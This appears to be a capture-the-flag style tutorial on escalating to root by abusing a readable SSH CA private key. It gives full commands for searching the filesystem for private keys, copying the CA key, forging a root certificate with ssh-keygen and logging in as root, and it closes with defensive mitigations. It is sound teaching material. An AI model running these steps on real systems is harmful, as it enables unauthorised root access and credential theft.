# SSH Certificate Authority (CA) Abuse — Privilege Escalation

## The Core Idea

SSH supports two ways to authorize a login with public-key auth:

1. **The `authorized_keys` model** (common) — the server keeps an explicit list
   of every public key allowed for an account. To log in, your key must appear
   in that list.

2. **The certificate model** (less common) — the server is told to trust a
   **Certificate Authority (CA)**. Instead of listing individual keys, it
   accepts **any** public key that carries a valid **certificate signed by that
   CA**. The CA keypair becomes the single source of truth for "who is allowed
   in".

The entire security of the certificate model rests on one assumption: **only
trusted administrators hold the CA private key.** Whoever possesses that private
key can *sign a certificate for any username they choose* — including `root` —
and `sshd` will accept it as legitimate.

So the privilege escalation is simple to state:

> If a low-privileged user can **read the CA private key**, and `sshd` is
> configured to **trust that CA for user authentication**, the user can mint a
> certificate that says "I am root" and log in as root.

No password cracking, no binary exploitation, no file overwrite as root. You
produce a credential the server was explicitly told to trust.

---

## Prerequisites Checklist

- [ ] You have a shell as some low-privileged user
- [ ] You can **read** an SSH CA **private** key (often via group permissions
      or a world-readable file)
- [ ] `sshd` is configured with **`TrustedUserCAKeys`** pointing at the matching
      CA **public** key
- [ ] The target username (`root`) is an allowed principal (or principal
      restrictions aren't enforced)

Remove any one of these and the attack fails — see the conditions table at the
end.

---

## Background — SSH Certificates, Technically

An SSH certificate is **not** an X.509/TLS certificate. It's an OpenSSH-specific
format produced by `ssh-keygen`. A **user certificate** bundles:

- the **user's public key** being certified,
- a **key ID** (a free-text label, used in logs),
- a list of **principals** — the usernames this certificate is valid for,
- a **validity window** (not-before / not-after timestamps),
- optional **critical options / extensions** (e.g. force-command, source
  restrictions, whether a PTY/port-forwarding is allowed),
- and a **signature produced by the CA private key** over all of the above.

When a client connects, it presents its private key **and** the certificate.
`sshd`:

1. Checks the certificate's signature against a CA public key it's told to
   trust (`TrustedUserCAKeys` or a `cert-authority` line in `authorized_keys`).
2. Verifies the certificate is currently within its validity window.
3. Verifies the **login username appears in the certificate's principal list**
   (unless `AuthorizedPrincipalsFile` / principal enforcement is configured
   otherwise).
4. Verifies the client actually owns the private key matching the certified
   public key (standard public-key challenge).

If all pass → authenticated. Notice step 3: the username is validated against
whatever principals the **CA chose to sign**. Control the CA key → control the
principals → impersonate anyone.

---

## Step 1 — Establish Context (who am I, what groups?)

Group membership is the usual way this key becomes readable, so start there:

```bash
id
```

Look for a **non-default group** (something like `deployers`, `ca`, `ssh`,
`ops`). That group often exists specifically to grant access to deployment or
signing material.

---

## Step 2 — Find What That Group Can Read

Search for filesystem objects owned by the suspicious group:

```bash
# directories owned by the group
find / -group <groupname> -type d 2>/dev/null

# any file owned by the group
find / -group <groupname> 2>/dev/null
```

You can also hunt broadly for CA material regardless of group:

```bash
# private keys you can read, under common locations
find / -name 'ca' -o -name 'ca_key' -o -name '*ca*key*' 2>/dev/null
grep -rl 'BEGIN OPENSSH PRIVATE KEY' /opt /etc /srv /home 2>/dev/null
```

The target is a readable file that turns out to be a **private** SSH key used
as a CA (often found next to a matching `*.pub`).

---

## Step 3 — Confirm the File Is a CA Private Key

```bash
cat /opt/principal/ssh/ca          # the private key
file /opt/principal/ssh/ca
ssh-keygen -l -f /opt/principal/ssh/ca.pub   # fingerprint of the public half
```

An OpenSSH private key begins with:

```
-----BEGIN OPENSSH PRIVATE KEY-----
```

A CA keypair is physically identical to any other SSH keypair — what makes it a
"CA" is purely that `sshd` has been told to trust it for signing. So the next
step (confirming trust) is what proves this is actually the game-over key.

---

## Step 4 — Confirm sshd Trusts This CA

Read the daemon config and its drop-in directory:

```bash
cat /etc/ssh/sshd_config
# modern distros split config into drop-ins:
cat /etc/ssh/sshd_config.d/*.conf 2>/dev/null
grep -ri 'TrustedUserCAKeys\|AuthorizedPrincipals' /etc/ssh/ 2>/dev/null
```

The directive that matters:

```
TrustedUserCAKeys /opt/principal/ssh/ca.pub
```

This tells `sshd`: "accept any user certificate signed by the CA whose public
key is in this file." Since we hold the matching **private** key, we can forge
certificates it will accept.

> Note: trust can also be expressed per-account with a `cert-authority` prefix
> inside an `authorized_keys` file, e.g.
> `cert-authority ssh-ed25519 AAAA... ca`. Check both.

If **`AuthorizedPrincipalsFile`** is set, there may be an allow-list of which
principals each account accepts — but in most misconfigured boxes it's absent,
so any principal we sign is accepted.

---

## Step 5 — Forge a Root Certificate and Log In

```bash
# 1. Generate a fresh keypair for ourselves (no passphrase)
ssh-keygen -f mykey -N ""

# 2. Copy the CA private key somewhere we control, with strict perms.
#    ssh-keygen refuses to use a key file that is group/world readable.
cat /opt/principal/ssh/ca > ca_key
chmod 600 ca_key

# 3. Sign OUR public key, producing a certificate valid for root:
ssh-keygen -s ca_key -I "root" -n root -V +1h mykey.pub

# 4. Log in; the client auto-presents mykey-cert.pub alongside mykey
ssh -i mykey root@localhost
```

### Flag-by-flag breakdown of the signing command

| Flag        | Meaning |
|-------------|---------|
| `-s ca_key` | Sign using this **CA private key** (the exfiltrated one). |
| `mykey.pub` | The subject being certified — **our** generated public key. |
| `-n root`   | **Principal(s).** This is what makes the cert valid for the `root` login. Comma-separate for multiple (`-n root,admin`). |
| `-I "root"` | Key ID — a label recorded in `sshd` logs. Does **not** grant access by itself. |
| `-V +1h`    | Validity window (now → +1 hour). Keeps the cert from being valid forever. |

The command writes **`mykey-cert.pub`** next to `mykey`. When you run
`ssh -i mykey`, OpenSSH automatically looks for `<keyfile>-cert.pub` and
presents it. Confirm the certificate's contents before using it:

```bash
ssh-keygen -L -f mykey-cert.pub
# shows: Signing CA, Key ID, Principals: root, Valid: ...
```

Since `sshd` trusts the CA (Step 4), the forged certificate is accepted as
valid proof of identity for `root` — without root's password and without any
entry in `/root/.ssh/authorized_keys`:

```bash
id            # uid=0(root)
cat /root/root.txt
```

---

## Why This Attack Works — The Conditions

Both must hold simultaneously:

| Condition | Why it matters |
|-----------|----------------|
| You can **read the CA private key** | Lets you *sign* certificates in the CA's name. |
| `sshd` **trusts that CA** (`TrustedUserCAKeys` / `cert-authority`) | Makes the server *accept* your forged certificate. |

Break either one and the attack fails:

- No read access to the private key → you can't sign anything.
- CA not trusted by `sshd` → your certificate is just an unrecognised key.

This is the same class of trust failure as leaking a TLS CA key, a JWT signing
secret, or a code-signing certificate: **possession of a signing key equals the
authority to forge every identity the key is trusted for.**

---

## Defensive Mitigations

**Protect the CA private key like root itself.** It should be `root:root` and
`0600` (or `0400`), never readable by a group or by `other`. A signing key
readable by a non-root group is equivalent to handing that group root.

```bash
chown root:root /opt/principal/ssh/ca
chmod 600 /opt/principal/ssh/ca
```

**Keep the CA key off production hosts.** Ideally certificates are signed on a
separate, hardened signing host (or an HSM / Vault) and only the resulting
short-lived certificates are distributed. The daemon only ever needs the CA
**public** key.

**Enforce principals explicitly.** Use `AuthorizedPrincipalsFile` so each
account only accepts a defined principal list, instead of trusting whatever the
CA signs. Restricting which principals may map to `root` limits blast radius.

**Issue short-lived certificates** (`-V`) and consider adding restrictions
(`-O no-port-forwarding`, `-O source-address=...`, force-command) when signing
legitimately — so even a leaked *certificate* (not the CA key) ages out quickly.

**Audit for suspicious logins.** `sshd` logs the certificate Key ID on
authentication; alert on unexpected `root` logins by certificate, and monitor
reads of the CA key file.

---

## Quick Reference

```bash
# 1. Context — look for a non-default group
id

# 2. What can that group read?
find / -group <group> 2>/dev/null

# 3. Confirm it's an SSH private key (CA)
file ./ca; head -1 ./ca        # BEGIN OPENSSH PRIVATE KEY

# 4. Confirm sshd trusts the CA
grep -ri TrustedUserCAKeys /etc/ssh/

# 5. Forge a root cert
ssh-keygen -f mykey -N ""
cp /path/to/ca ca_key && chmod 600 ca_key
ssh-keygen -s ca_key -I root -n root -V +1h mykey.pub
ssh-keygen -L -f mykey-cert.pub      # verify principals=root

# 6. Log in as root
ssh -i mykey root@localhost
```
